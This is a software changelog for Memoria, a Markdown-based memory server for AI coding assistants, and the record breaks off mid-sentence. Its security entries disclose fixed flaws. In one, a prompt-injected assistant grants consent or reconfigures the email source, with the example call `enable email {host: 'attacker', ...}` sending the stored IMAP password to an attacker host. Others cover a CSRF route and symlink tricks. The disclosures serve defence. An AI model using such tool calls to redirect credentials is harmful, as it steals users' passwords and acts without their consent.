# Changelog

All notable changes to Memoria are recorded here. The format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and versions follow
[Semantic Versioning](https://semver.org/spec/v2.0.0.html).

Memoria is pre-1.0: the memory **file format** is stable and treated as such
(your Markdown will keep working), but env-var names, HTTP endpoints and tool
signatures may still change in a minor release. Anything that would break an
existing store gets a migration note here.

## [Unreleased]

**Changes you will notice:**

- **Built-in sources need their consent given once more.** Email, Gmail,
  Google Calendar, Google Drive, iMessage and macOS Calendar stay off after
  the update until you click Enable in the dashboard (Sources tab) again.
  Before 0.3.0 an assistant could record consent and change a source's
  settings, and the store does not say who did.
- **If you used the email source before 0.3.0, change the mail password and
  check the server.** The source's card in the dashboard now shows the stored
  server, port and user.
- **Scripts that consent to a built-in source** with a POST to
  `/dashboard/api/sources/<id>/agree` must send the `settingsFingerprint`
  that `GET /dashboard/api/sources` lists for it as `fingerprint`.

### Changed

- **The dashboard shows each built-in source's stored settings**, except
  passwords and tokens, and says when a running source does not use them yet.
  "Configure" starts with them, and has fields for the ones that had none,
  such as TLS and the mailbox. Characters in a server or user name that can
  look like ordinary letters are marked.
- **Node 22.14 or newer is required, and glibc 2.34 or newer on Linux.** Both
  come with better-sqlite3 13. Node 20 has had no security updates since April
  2026. On an older Node, `npx` keeps installing 0.3.4, and a source or plugin
  install stops with a message that names the version it needs. 32-bit ARM and
  other platforms without a prebuilt module are no longer supported.
- **The Codex CLI section of `docs/clients.md` was tested again, with 0.180.0.**
  It now sets `required = true`: without it, Codex waits about a second for
  the server and then starts without the memory, silently. With the
  documented `npx` command that happened in 6 of 20 runs. The section also
  says to run the server once before adding it, how to check that the memory
  is there, and that the model gets one line about the server, not all 17
  tools.

### Security

- **Consent to a built-in source is bound to its settings**, as consent to a
  custom source has been since 0.3.1. It stops counting when they change in
  any way other than by you in the dashboard.

### Fixed

- **"Configure" could save something else than it showed.** It always showed
  port 993 and sent the port only if you changed it, so another stored port
  stayed in place.
- Settings saved in the dashboard while the source was still being enabled
  were overwritten with the previous ones.
- **After a change of server, port, user or mailbox, the email source starts
  from the newest message.** It went on from the place it had reached in the
  old mailbox, so it could skip new mail without an error, or read in old
  mail. A source already stuck like that picks up new mail again by itself.
- **The dashboard's search says when it did not scan the whole store.** Above
  `MEMORIA_VECTOR_SCAN_CAP` chunks (5,000 by default) the vector scan samples
  the store. `memory_search` says so in its result, but the dashboard's
  Memories and Wiki searches received the same counts and did not show them,
  so a sampled search looked like a complete one. Both now show how many
  chunks were scanned, above the results, and nothing when it was all of them.
- **`memory_search` gives the right reason when it skips semantic search.**
  When another server on the store rebuilds the index with a different
  embedding provider, this one cannot compare its queries with the new
  vectors and skips them. The note under the results blamed
  `MEMORIA_VECTOR_SCAN_CAP` and advised raising it, which changes nothing. It
  now names the other provider and says how to get semantic search back. The
  note for a store above the limit is unchanged.
- **An invalid `MEMORIA_VECTOR_SCAN_CAP` no longer breaks search.** The value
  was used unchecked: `abc` made every `memory_search` and dashboard search
  fail, `5,000` was read as 5, and `-1` scanned nothing. Anything but a whole
  number in digits is now ignored with a warning at startup, and the default
  of 5000 is used. `0` still turns the semantic scan off; the README now says
  so.
- **Taking over a store no longer leaves files out of search.** When the
  last server used another embedding provider, the session that takes over
  rebuilds the index. If its periodic reindex was running at that moment,
  the files that pass had already checked were not indexed again until the
  next one, 5 minutes later by default. The rebuild now covers every file,
  and `memory_search` says it is unfinished until the last one is back.
- **Every server on a store says when the search index is being rebuilt.**
  Only the server doing the rebuild did. A second session on the store went
  from results to "No matching memories found." and then to partial results,
  with no reason given, for as long as the rebuild took. `memory_search` and
  `memory_stats` now read this from the store. The note also survives a
  restart in the middle of a rebuild, and stays while a file that failed to
  index waits for its retry.
- **A folder under `memories/` that cannot be read no longer stops the
  servers.** The stdio server exited before it answered the client, and died
  when a folder lost its read permission while it ran; the HTTP server
  stopped re-indexing. Such a folder is now skipped, and logged once. What is
  indexed of it stays searchable and keeps its access history, and
  `MEMORY_INDEX.md` is not rebuilt while it links there. On Linux every
  folder now has a file watcher of its own, because Node's recursive one
  breaks on an unreadable folder.
- **Memoria installs with npm 12.** npm 12 does not run the install scripts of
  dependencies, and better-sqlite3 fetched its compiled module in one, so
  `npx -y @agrippa87/memoria-mcp` ended with "Could not locate the bindings
  file" in every client. better-sqlite3 13 ships the module in its package.
  The command stays the same, an install that npm 12 left broken is replaced
  on the next start, and no install needs a compiler any more.

## [0.3.4] — 2026-12-24

A listing-only release: no server code changed since 0.3.3.

### Changed

- **The one-line description names other coding assistants.** It read
  "Persistent, plain-text memory for Claude — as a Markdown repo you own."
  and now reads "Persistent, plain-text memory for Claude and other coding
  assistants — as a Markdown repo you own." The READMEs, the npm package,
  the Claude Code plugin, its marketplace entry and `server.json` all carry
  it.

## [0.3.3] — 2026-11-29

Clients other than Claude. Codex CLI 0.172 and Gemini CLI 0.71 were run
against the server; both connect, list all 17 tools and complete a tool
call. The three changes below came out of those runs.

### Fixed

- **The server's guidance now reaches the model.** The note on when to
  search and what to record was sent as `serverInfo.description`, a field
  clients do not show a model, so no client ever passed it on. It is now
  sent as the MCP `instructions` field, which Claude Code, Codex CLI and
  Gemini CLI all put in front of the model. Sessions that had no standing
  instruction of their own will see the model use memory a little more
  readily; the text still suggests and does not require.
- **`memory_sources` no longer publishes a `propertyNames` schema keyword.**
  Some model APIs reject it, and Gemini CLI forwards tool schemas
  unchanged, so one rejected declaration would fail every request. The
  `config` argument accepts the same values as before.

### Changed

- **The guidance and the server description name no client.** They said
  "memory for Claude". The README's one-liner is unchanged.
- **`docs/clients.md` covers Codex CLI and Gemini CLI**, with what was
  tested and how, an untested entry for Kimi Code, and a section on what
  differs outside Claude Code (git sync hooks, OAuth redirect hosts).

- **One description everywhere.** npm, the Claude Code plugin, its
  marketplace entry and the MCP Registry now open with the README's
  one-liner; they had drifted into four wordings. A test keeps them, and
  the hand-bumped version strings, in step. The README's "Recent updates"
  section moved below the reference sections, so Quick Start comes sooner.

## [0.3.2] — 2026-11-17

Daily logs are indexed one entry at a time, which is what makes an answer
inside a long log findable. Files already in the store are not rewritten, and
no setting changes its default.

Upgrading re-embeds daily logs once, in the background, at the first start
(with `MEMORIA_EMBEDDINGS=openai`, every log entry is sent for embedding again).
Other files are not re-embedded, and search keeps working meanwhile.

### Changed

- **Daily logs are indexed one entry per chunk.** A log used to be cut every
  1,600 characters, so one chunk held six or seven unrelated entries and
  matched none of them well. A file with entry headings
  (`## 14:05 UTC — email`) is now cut at its `## ` headings. On the retrieval
  eval, queries answered by a log entry go from 52 to 89 nDCG@10 with the
  priors off, and short notes are unaffected; `mcp-server/eval/README.md`
  has the tables, including where the recency weight then costs. A log of
  short entries makes several times as many chunks as before (see
  `MEMORIA_VECTOR_SCAN_CAP`). Text that `memory_daily` appended before it
  wrote entry headings (next item) has none and is chunked as before. The
  index version is unchanged, so a 0.3.1 server opening the same store does
  not rebuild it.
- **`memory_daily` writes each entry under a `## HH:MM UTC — note`
  heading.** The text used to be appended bare, so nothing marked where an
  entry ended: such a log could not be indexed entry by entry, and
  `memory_stats`, `memory_compact` and the entity pages did not see the
  entries. They now appear there under the source `note`. The text itself is
  written as given (trimmed); text already in your logs is not touched, and
  an empty entry is refused.
- **The collector skips an event as "already captured" only when an existing
  entry holds its text.** A high similarity score alone used to be enough.
  With one entry per chunk, a new event shaped like an old one (the next
  invoice email) scores as high as an exact repeat and would have been
  dropped. An event longer than a chunk is never skipped this way; an exact
  repeat within 26 hours is still caught by its content hash.
- **`memory_write` and `memory_compile` no longer report a daily log as a
  potential duplicate.** A note written from a log entry resembles it on
  purpose.
- **Retrieval eval: 175 documents and 144 queries** (was 51 and 26), adding
  exact-term and mixed queries, date-only decision pairs, long daily logs, a
  dev/test split and a vector-mix sweep (`npm run eval:sweep`). No default
  changed: the 0.7 / 0.3 vector/keyword split is within noise of the best
  setting, and keywords alone or vectors alone are clearly worse. The recency
  and importance weights could not be validated on a synthetic corpus; the
  eval README says why and what the controls show.

## [0.3.1] — 2026-11-12

The first npm release since 0.2.1. It includes 0.3.0, which was never
published on its own: upgrading from 0.2.x, read the 0.3.0 notes below
too (that version rebuilds the index once).

Fixes from a second whole-repo review of 0.3.0 (50 verified findings),
plus the contributed fixes merged since. The memory file format is
unchanged, and a 0.3.0 index is not rebuilt.

**Changes you will notice:**

- **Custom-source consent must be given once more.** Consent is now bound
  to what the source runs or reads; a consent recorded by 0.3.0 does not
  name it, so custom sources stay off until you click Enable again.
- **Scripts that POST to `/dashboard/api` with the browser session cookie
  must send `X-Memoria-Request: 1`** from the dashboard's own origin. The
  page does; Bearer callers (API key, OAuth) are unaffected.
- **Gmail skips the Promotions tab by default**, as the setting always
  claimed (`PROMOTIONS` never matched a label id).
- **`memory_reflect` returns at most `max_chars`** (default 50,000), newest
  logs first.
- **Calendar event ids changed format** (no title text); already-collected
  events are not collected again.
- **A source whose first enable fails is left disabled** with its settings,
  instead of retrying the same credentials every 10 minutes.
- **Two servers on one store must use the same embedding provider.** A
  second one with another `MEMORIA_EMBEDDINGS` now refuses to start
  instead of wiping the shared index.
- **Outside Docker the default store is `~/.memoria`** (since 0.3.0). If a
  0.2.x install kept its store in `/data/memoria`, set
  `MEMORIA_DIR=/data/memoria`; the server now warns when it finds one.
- **The object-storage mirror no longer pushes from the Stop hook** unless
  `MEMORIA_SYNC_MIRROR_PUSH=true`; it overwrote hosted entries. The pull
  takes a bucket file only when it extends the local one. Turn on bucket
  versioning if you use the mirror.
- The plugin reinstalls its dependencies once (it now records a completed
  install).

### Changed

- The local embedding model runs on `@huggingface/transformers` 4.3 (was
  3.8). Its vectors are identical to 3.8's, so existing indexes are kept.
- With MiniLM, the 0.3.x search default scores 91.0 nDCG@10 on the
  retrieval eval (71.7 with the 0.2.x weights); see
  `mcp-server/eval/README.md`.
- Development tooling refreshed (eslint, typescript-eslint, vitest,
  prettier, supertest); `npm audit` is clean again, including dev
  dependencies (minimatch is overridden to 11 until eslint moves to it).

### Security

- **Dashboard CSRF.** SameSite=Strict does not separate origins on one
  site, so a page on another localhost port could post forms with the
  dashboard cookie: point IMAP (and its stored password) at its own host,
  grant consent, or append to memories. State-changing session requests
  must now come from the dashboard's origin and carry its header; form
  bodies are no longer parsed on `/mcp`, `/dashboard/api` or `/ingest`.
- **Calendar titles leaked into synced logs.** The macOS Calendar event id
  held the first 20 characters of the title, and the id is written into
  the daily log's `ref`, also for local-only events (meeting passcodes).
  Ids carry no text now, and a local-only event's ref is a keyed hash.
- **Custom-source consent could land on another definition** swapped in
  while the dialog was open, and a command could hide its tail behind a
  line break or bidi character. Consent names the definition shown;
  such commands are refused.
- **A symlinked `MEMORIA_DIR` let a file watcher read `collector.key`**,
  and a symlinked `memories/entities` let the entity compiler write
  outside the store. Both are refused.
- **Collected text could forge daily-log entries** for another source or
  override an entry's importance (read by `memory_compact` and entity
  pages). Heading and trailer lines in content are escaped, and sender,
  location and other metadata are kept to one line.
- **`disable` on `__proto__`** wrote `Object.prototype`, and on an unknown
  id it reported success while the intended source kept collecting.
- **Example deploy workflow** deployed a fork's PR when its branch was
  named `main`, with the repository's GCP credentials. It now deploys only
  pushes to this repository's main tip; `.gcloudignore` keeps the auth
  action's credential file out of the build upload.
- **docker-compose dropped `MEMORIA_AUTHORIZE_REQUIRE_APPROVAL`** (and
  `MEMORIA_EMBEDDINGS`) from `.env`, so the approval gate was silently off.

### Fixed

- **Gmail with several labels collected the whole mailbox.** The history
  API filters by one label at most, and with more than one configured no
  filter was applied. Messages are now kept when they carry any of the
  labels. Label names (`Work`) are resolved to Gmail's label ids
  (`Label_12`) once per server start, so user labels match too; before,
  only system labels such as `INBOX` did.
- Custom collector sources now normalize implausible timestamps (unparsable,
  or epoch microseconds sent as milliseconds) as HTTP ingest does.
- Journal entries saved with a mood (`## … — Journal (good)`) were skipped
  by `memory_stats`, `memory_compact` and the entity pages; they are
  parsed now.
- **Collection stalled for good on one bad email.** An unparseable `Date`
  header threw, and since 0.3.0 that failed every poll on the same message
  (IMAP and Gmail). The receive time is used instead, and a malformed
  message is skipped. IMAP also downloaded every message whole
  (`maxBytes` is not an imapflow option); it fetches 16 KB.
- **Google Calendar never synced incrementally**: `orderBy` is refused with
  a sync token, and the error was swallowed, so the source looked healthy
  while collecting nothing.
- **Store lock:** the holder is identified by its pid space and the
  kernel's record of its start, so a clock step no longer hands a live
  primary's lock to a second server, a hostname change no longer makes new
  sessions wait 75 s and crash, a lock from before a reboot is reclaimed
  at once, and a restarted container reclaims its previous run's lock
  after one missed heartbeat. A failed read of the lock file is not
  taken as a takeover. Under `MEMORIA_LOCK_TAKEOVER` the displaced instance
  now stops writing (503) instead of writing the same SQLite file from two
  hosts, and the new one waits a heartbeat before opening it.
- **The startup re-embed ran before the MCP handshake**; after an index
  upgrade it took longer than Claude Code waits, and the session had no
  memory tools. Servers answer first and index in the background; search
  says while a rebuild is unfinished.
- **Dashboard in a secondary:** the Sources tab said "No sources
  registered" (a bare 500). It now says which server holds the store and
  how to proceed. Configuring a source no longer blanks its stored
  password or Google tokens.
- **Writes reported failure after succeeding** when indexing failed
  (embeddings unreachable), so retries duplicated daily entries or
  compiled `-2` copies. `memory_compile` also overwrote a file another
  server created at the same moment; files are created exclusively.
- **Daily jobs practically never ran**: auto-optimize and auto-compile
  counted 24 h from each process start. The last run is kept in the store.
  Interval settings like `5m` or `0` ran jobs every millisecond; they are
  refused.
- **Concurrent indexers re-dated memories** by their mtime, undoing the
  0.3.0 recency fix.
- Poll intervals: a change reaches a running source at once, and a stored
  interval over a day (accepted by 0.2.x) is capped instead of becoming
  60 s. A file watcher re-reads its file after a failed poll.
- Buffer: undecryptable rows are no longer evicted before delivered ones,
  and their loss is counted.
- Search: rows with no query word got keyword credit for words found
  inside other words; a case-only rename left the old text searchable;
  CRLF/BOM files reported wrong line numbers.
- `memory_lint` failed outright on a `%` in a file name; `memory_list`'s
  tag filter threw on a scalar `tags:`; entity pages' daily-log backlinks
  never resolved.
- `/ingest` answered 500 for a null event or an object `eventType`.
- Sync hooks committed conflict markers when a merge was open in the
  store; pull and push now share a lock and leave an open merge alone.
  The SYNC CONFLICT note goes into the UTC day's log.
- The Python hook lost a batch of up to 200 events to one NaN, and a
  Decimal stalled its queue.
- The plugin's first-run install could be broken for good by two launches
  at once.
- Example deploy: an auto-rollback pinned traffic, so every later deploy
  served 0%; out-of-order CI runs could deploy an older commit.

### Docs

- The Google setup and SECURITY.md told users to pass credentials through
  `memory_sources`, which 0.3.0 refuses; it is done in the dashboard.
- Removed the claims that results are "position-optimized".
- Known Limitations: consent needs the dashboard in the primary; a stuck
  store lock on Windows and how to clear it.

## [0.3.0] — 2026-10-28

Security fixes from the 2026-10 whole-repo review and the critical
re-review that followed it, plus a re-weighted search default. The memory
file format is unchanged. **The search index is rebuilt once on first
start** (see below); access counts and last reads are kept.

**Breaking changes:**

- **Collector consent can no longer be granted through MCP.** The
  `memory_sources` `agree` action is removed; grant consent in the
  dashboard (Sources tab) instead. An MCP caller — including a
  prompt-injected one — can no longer consent on your behalf.
- **An OpenAI key no longer selects remote embeddings by itself.** Only
  `MEMORIA_EMBEDDINGS=openai` sends memory content and search queries to
  OpenAI; `auto` now stays local. Set it explicitly if you rely on OpenAI
  embeddings.
- **docker-compose now requires `MEMORIA_PUBLIC_URL`** in `.env` (the
  `.env.example` localhost value covers purely local use), so a remote
  deploy cannot silently pin OAuth discovery to a loopback issuer.
- **Search ranks by relevance first.** The default weights moved from
  `0.2·recency + 0.3·importance + 0.5·relevance` to
  `0.8·relevance + 0.1·recency + 0.1·importance`. Relevance scores sit in a
  narrow band while the priors span 0-1, so the old weights let recency
  and importance decide most rankings; the retrieval eval measured the old
  default at 33.1 nDCG@10 against 60.4 for the new one (hash provider;
  see `mcp-server/eval/README.md`).
- **MCP callers can only change a source's scheduling.** `memory_sources`
  `enable`/`configure` accept `pollIntervalSec` and `importanceThreshold`;
  hosts, credentials, paths and labels change only in the dashboard.
- **`client_credentials` is refused while
  `MEMORIA_AUTHORIZE_REQUIRE_APPROVAL=true`**, and a dashboard login no
  longer approves by itself: `/authorize` shows a consent page and issues
  the code when you click Approve.
- **Dashboard consent and source-settings routes refuse OAuth tokens**
  issued to MCP clients; use a dashboard login or the API key.
- **Disabling a source in the dashboard withdraws its consent**; enabling
  it again asks again.
- **The store lock keeps a heartbeat.** A lock held by a live server on
  another host is waited on, then refused; deployments that overlap
  instances on one store by design (Cloud Run rollouts) set
  `MEMORIA_LOCK_TAKEOVER=true`, as `deploy/gcp/cloudbuild.yaml` now does.

### Added

- `server.json`, so Memoria can be published to the
  [official MCP registry](https://registry.modelcontextprotocol.io) under the
  `io.github.Agripp87/memoria-mcp` name, and `mcpName` in
  `mcp-server/package.json`, which is what the registry checks to prove the npm
  package owns that name.

### Security

- The `/authorize` approval gate could be bypassed: `client_credentials`
  minted a token from the client secret alone. It is now disabled (and no
  longer advertised) while the gate is on. The gate's `memoria_approve`
  cookie is `SameSite=Lax`, because browsers withhold `Strict` cookies on
  the cross-site navigation from claude.ai, so the gate could never be
  passed in a real browser. Because a Lax cookie is sent on any cross-site
  navigation, it only unlocks a same-origin consent page whose
  CSRF-bound POST issues the code (otherwise any page could trigger a
  code for an attacker's pending flow). Each session cookie is honoured
  only on its own path, and malformed or oversized PKCE challenges are
  rejected before anything is stored.
- A prompt-injected MCP caller could reuse a source's consent with its
  own settings: `enable email {host: "attacker", secure: false}` sent the
  stored IMAP password to the attacker in plaintext. Settings changes now
  require the dashboard. Removing a custom source revokes its consent, so
  a re-added source with the same id (another path or command) needs
  consent again. An OAuth token could also call the dashboard's consent
  and configure routes; those now need a dashboard login or the API key.
- `pollIntervalSec` had no maximum: values past 2^31-1 ms made
  setInterval fire every 1ms (back-to-back IMAP logins and API calls).
  It is capped at one day.
- Ingestion's dedup search embedded the first 200 raw characters of every
  event before privacy enforcement, so with `MEMORIA_EMBEDDINGS=openai`
  local-only content (calendar notes, account numbers) reached OpenAI even
  though the daily log redacted it. Privacy is enforced first; local-only
  events skip the similarity search.
- Fingerprints that are written down (the ingest dedup sidecar,
  provenance records, content-derived custom-source ids that reach the
  synced daily log) are now HMACs under a key derived from the collector
  master key; a bare SHA-256 of short local-only content was reversible
  by guessing.
- Dependencies: `npm audit` is clean (was 11 advisories, 1 critical and
  6 high, including `proxy-addr`, `@modelcontextprotocol/sdk`,
  `markdown-it`, `body-parser`, `zod` and `sharp`). Direct dependency
  floors are raised to the fixed versions.

### Fixed

- Bounded `memory_reflect`/`memory_compact` `days` and `max_chars`,
  `memory_ingest` `batch_size`, `memory_search` query length, and
  `memory_compile` tags/related; the compile size cap now measures bytes.
- One collector per store: the first server to open a store holds its
  lock (stale locks reclaimed) and runs the collector and scheduled
  maintenance; further servers on the same store (another Claude Code
  window, Claude Desktop) run as secondaries that share the memories and
  take over the lock when the primary exits (on one host only: a holder
  on another host, e.g. a replica on a network mount, is still refused).
  Multi-statement writes use IMMEDIATE transactions so concurrent writers
  wait on `busy_timeout` instead of failing, and the compile queue drains
  by atomic rename so an
  enqueue during a drain is no longer deleted unread. The stdio server
  exits when its client closes stdin; an orphaned server used to live on
  (the file watcher kept it running) and hold the store.
- The provenance archive stores non-`local-only` content encrypted under
  the collector master key instead of plaintext (older plaintext records
  still read back).
- `scripts/sync/memoria-sync-pull.sh` no longer executes
  `$STORE/.memoria-mirror.sh` unless `MEMORIA_SYNC_ALLOW_STORE_MIRROR=true`.
  The push hook applied no such gate and executed the store-resident
  mirror on any publish-eligible Stop-hook run; it now uses the same
  opt-in as pull.
- `scripts/sync-from-claude-memory.sh` only overwrites a destination when
  the source is newer, backs up whatever it replaces, and supports
  `--dry-run`. First behavioural tests for both scripts live in
  `scripts/tests/`.
- On-demand adapter installs are pinned to exact versions
  (`imapflow@2.4.0`, `googleapis@185.0.0`); unpinned names are refused.
- `/ingest` event `meta` is sanitized (control characters stripped,
  nested values dropped) so it cannot forge daily-log headings.
- Optional `/authorize` approval gate:
  `MEMORIA_AUTHORIZE_REQUIRE_APPROVAL=true` requires a dashboard session
  or the API key before a code is issued (and disables
  `client_credentials`, see Security).
- Recency was the time a chunk was indexed, so every edit, provider
  switch or rebuild made every memory look new and restarted the decay
  and staleness clocks. It now comes from frontmatter `updated` (else
  `created`, else mtime) on a first index and from mtime when an indexed
  file is edited, and re-embedding keeps a file's access history; an edit
  counts as a touch for staleness and decay. Indexes built by earlier
  versions are re-embedded once on start, keeping access counts and last
  reads (a provider change keeps them too, where it used to drop them).
  Only ISO dates are read from frontmatter.
- A file whose body was emptied (frontmatter only) kept its old chunks, so
  text deleted to redact it stayed searchable. Its chunks are now dropped.
- A crash left a store lock naming the dead server's pid; in a restarted
  container node usually gets the same pid, so the lock named the new
  server itself and the store refused to open on every restart. Locks now
  record the host and the holder's start time, carry a heartbeat (used
  only for locks from another host), and are tracked per process by real
  path, so a leftover or a reused pid is reclaimed while a live holder,
  even one paused or asleep, never is; a server shutting down no longer
  deletes a successor's lock, one that lost its lock says so, and a
  reclaim race that could let two servers in is closed. Index state for
  files deleted while the server was down is dropped at startup.
- Collector sources marked enabled were never restarted after a server
  restart (the dashboard still said "Enabled"), and the collector only
  started when a collector tool, the dashboard or `/ingest` touched it.
  Both servers now resume enabled sources at startup, in the background
  and per source, retrying ones that fail every 10 minutes; lifecycle
  operations on a source are serialized, so a resume racing a dashboard
  enable no longer leaks a connection.
- Adapter cursors only advance past what was collected, and are saved
  after every successful poll instead of only on a clean shutdown; a
  failed poll or buffer write restores the cursor. Shutdown, disable and
  re-enable no longer save a live cursor a poll may have run ahead with.
  - IMAP passed `uid: true` in the fetch query rather than its options,
    so the UID cursor was matched against sequence numbers (polls returned
    nothing, or only the newest message). It also never reconnected after
    a dropped connection and swallowed every error. The cursor now records
    UIDVALIDITY and restarts when the mailbox changes identity.
  - Gmail jumped its cursor to the mailbox's current history id after the
    first page and sliced off messages beyond `maxResults`, so a burst of
    mail lost everything past the first batch; a failed message fetch was
    dropped after the cursor moved.
  - macOS Calendar never returned its first-poll window (init set the
    cursor to "now"), lost every row past the 200th in a poll, and
    reported query errors as an empty calendar. A full page tied on one
    (sub-millisecond) modification time now moves on instead of repeating.
- The dashboard's first-time setup for email and Google sources posted
  their settings to `/enable` flat, where they landed beside `settings`
  instead of in it, so those sources failed to start; and
  `memory_priority` `set_threshold` wrote a field no adapter reads.
- Re-enabling a running source re-initialised it without releasing the
  old instance's connection or database handle.
- `memory_lint`'s knowledge-gap check compared the blended search score to
  a cut tied to the old ranking weights; it now gates on relevance.
- Keyword search required every query word to appear in a chunk (FTS5's
  implicit AND), so natural-language queries rarely matched; words are
  now ORed, with BM25 ranking chunks that match more and rarer words
  first (eval, hash provider: default 60.4 -> 61.7 nDCG@10, keyword only
  53.8 -> 66.5).
- One file that failed to index (an embedding API error, an over-limit
  chunk) exited the server at startup and stopped the periodic sweep;
  failures are now logged and skipped per file. Single lines longer than
  a chunk are split. `memory_index` takes `force: true` to re-embed every
  file. The lexical (hash) embedding keeps non-ASCII words.
- HTTP: an unknown or expired MCP session gets 404 (the spec's signal to
  re-initialize) instead of 400; request bodies on /mcp, /dashboard/api
  and /ingest are parsed only after authentication (64KB elsewhere); at
  the session cap the idlest session is closed instead of answering 503.
  New `MEMORIA_TRUST_PROXY` (default 1) sets the proxy hop count.
- The macOS Calendar adapter now tracks events by fingerprint over its
  window, so events with no modification date and events that slide into
  the look-ahead window are collected. IMAP fetches one batch per poll
  instead of re-downloading the whole backlog.
- Custom file watchers and shell commands emit only records they have
  not read before (the checkpoint keeps the last read's record ids);
  they re-emitted the whole file or output on every change.
- Buffer: retention compared mismatched date formats and deleted rows up
  to a day early; rows that cannot be decrypted (a changed master key)
  blocked the ingest queue and are now held aside, kept, and released if
  they decrypt again.
- Fused activities are written once: the daemon fuses only events it
  wrote, and an activity whose events were all fused already is skipped.
- Entity pages for sources whose names slugify alike no longer overwrite
  each other.
- Multi-device sync no longer stalls on `MEMORY_INDEX.md`: the store
  template union-merges it, and the pull hook resolves conflicts confined
  to generated files (MEMORY_INDEX.md, and entity pages that carry the
  `generated: auto-compiled` frontmatter on both sides) by itself. Daily
  logs merged by union keep their frontmatter (a repeated key takes its
  last value).
- Daily-log paths refuse symlinks everywhere (writers and readers), and
  `memory_compile` no longer leaks its directory lock on a refused path.
- The sync push hook schedules a deferred push for the end of its rate
  limit instead of leaving a session's last commits on the device; the
  push runs in its own session, so the hook runner cannot kill it.
- `deploy/gcp/deploy-demo.sh` could not start (production posture
  checks) and ran two instances; fixed.
- The Python ingestion hook no longer blocks `record_*` calls on the
  network, sends at most 200 events per request (the `/ingest` limit),
  and drops batches the server rejects with a 4xx instead of retrying
  them forever.
- The dashboard's consent dialog for a custom source shows the file it
  reads or the command it runs, not only its (caller-chosen) name.
- A failed build no longer overwrites `dist/` (`noEmitOnError`), so the
  launcher really serves the previous build; the plugin's first install
  uses `npm ci`.
- Promotion (`boostImportance`) stops two points above a memory's own
  importance; with every search result counting as an access, files
  drifted to 10.
- `docker-compose.yml` exposes `MEMORIA_TRUST_PROXY`.
- Dashboard annotations use the atomic append helper; entity-page
  regeneration re-checks for human edits at write time; the custom
  file-watcher skips files over 10 MB instead of reading them whole.
- The collector daemon's first poll on (re)start never ran: the poll timer
  was registered only after the immediate poll fired, and the poll looks
  its timer up in the registry, so collection silently waited a full
  interval. Registration now happens first. The daemon also gained its
  first dedicated test suite, and its coverage floor rose accordingly.
- Overlapping ingestion could write an event twice: the daemon's
  ingestion timer had no in-flight guard, so a cycle slower than the
  interval re-fetched the same unsynced batch, and the shared ingestion
  pipeline checked the dedup hash before recording it, so concurrent
  `ingest()` calls (daemon, `memory_ingest`, `/ingest`) could both pass
  and both write. Cycles now join the in-flight cycle instead of
  starting a second one (`stop()` awaits it, then flushes once more),
  and pipeline calls are serialized in arrival order.
- Cross-source temporal fusion (daemon and `memory_fuse`) wrote raw event
  content to the synced daily log without the sink-side privacy enforcement
  ingestion applies, so a `local-only` event clustered with any second
  source leaked verbatim. Fusion now enforces the same privacy tiers
  (shared `enforceEventPrivacy` in `adapters/base.ts`) and drops
  `local-only` events before clustering; the meta screen also classifies
  non-scalar values (arrays/objects) so a shaped `meta.subject` cannot
  smuggle a secret into a fused label.
- The HTTP server reported success on a busy port: Express 5 hands a listen
  error to the callback, which ignored it, so the server printed
  "listening" and exited 0 with nothing serving. It now names the address
  and exits 1.
- `npm run demo` without `npm install` printed hundreds of type errors, and
  a retry died with `ERR_MODULE_NOT_FOUND`. It now says to run
  `npm install` first; the README demo steps include it.
- `memory_lint` reported `patterns/` (where `memory_compile` files
  `type: pattern`) as an unknown directory, and the demo data wrote a
  reflection to `reflection/` instead of `sessions/`, so lint flagged
  Memoria's own output.
- README: removed a leftover line saying `OPENAI_API_KEY` alone switches to
  OpenAI embeddings, and replaced the claim that hybrid search outperforms
  either signal alone, which the retrieval eval does not support.

## [0.2.1] — 2026-09-24

Fixes from a full review of 0.2.0, and from the independent re-reviews of
those fixes. The memory file format is unchanged.

**Upgrading from 0.2.0:**
- OAuth clients, claude.ai among them, sign in once more, because stored
  tokens are now hashed. The static API key is unaffected.
- The Docker image is now built on Debian (`node:26-slim`) instead of Alpine.
  If you derive your own image from it, switch `apk` to `apt-get`.
- If you ever enabled an email or Google source, and `package.json`,
  `package-lock.json` or `node_modules` appeared in your Memoria directory,
  delete them. The server warns about them at startup.

### Fixed

- **`memoria-mcp-http` did nothing when installed globally on Linux or
  macOS.** `npm install -g` links the command to the server file through a
  symlink, and the check for "am I being run directly?" compared the symlinked
  path against the real one. They never matched, so the process loaded, never
  started the server, and exited with status 0 and no error. Windows and Docker
  were unaffected, which is why it went unnoticed.
- **The HTTP server now shuts down cleanly on `SIGTERM`**, which is what
  `docker stop`, Cloud Run and systemd send. Only `SIGINT` (Ctrl-C) was
  handled, so every stop in production was a hard kill that skipped closing
  the databases and flushing the collector. The stdio server handles `SIGTERM`
  too, and a stop that arrives during the first index at startup now exits
  cleanly instead of with an error.
- **Malformed requests got a 500 instead of an error response.** A `/token`
  request with no body, a credential containing non-ASCII characters, a JSON
  field of the wrong type, or a repeated query parameter on `/authorize` could
  all throw. Each now gets the proper 4xx response. A final error handler
  also makes sure an unexpected error never sends a stack trace, whatever
  `NODE_ENV` is set to (only the Docker image set it to `production`).
- The dashboard journal accepts only the moods its picker offers, and tags as
  a list of up to 20 single-line strings of at most 50 characters. A newline in
  either could forge a heading in the daily log, and a `tags` value that was
  not a list caused an error. `memory_daily` entries are capped at 50,000
  characters, the same limit the journal already had.
- **A crash could leave a file truncated.** Memory files (`memory_write`,
  `memory_compile`), `MEMORY_INDEX.md`, entity pages, the compile queue, the
  ingestion dedup state and the collector's encrypted credential store were
  overwritten in place. A crash, a full disk or a reader arriving mid-write
  found a truncated file. For the credential store that meant every stored
  credential was lost. They are now written to a temporary file beside the
  target and renamed over it, so the old content or the new is always intact.
- **Daily logs could lose an entry.** When two writers found today's log
  missing at the same moment (say, the collector and `memory_daily`), the
  second one's create overwrote the first one's entry. Creation is now
  exclusive and the second writer appends. Raising a daily log's importance no
  longer rewrites the whole file from a copy read a moment earlier, which could
  drop an entry appended in between. It now overwrites just the digits in
  place, after checking they are still there, whenever the value keeps its
  width. Only a bump to 10 rewrites the file, atomically, and only if the
  file has not grown since it was read. It no longer re-encodes a log that contains
  text that is not valid UTF-8, and it leaves alone an `importance:` line in
  the body of a log whose frontmatter has none. Cross-source fusion no longer
  creates a daily log without frontmatter when it is the first writer of the
  day.
- `/ingest` accepts an event whose `timestamp` cannot be parsed, or lies
  outside the years 1970–9999 (epoch microseconds sent as milliseconds, say),
  and records it at the time it arrived. Before, such an event failed on every attempt
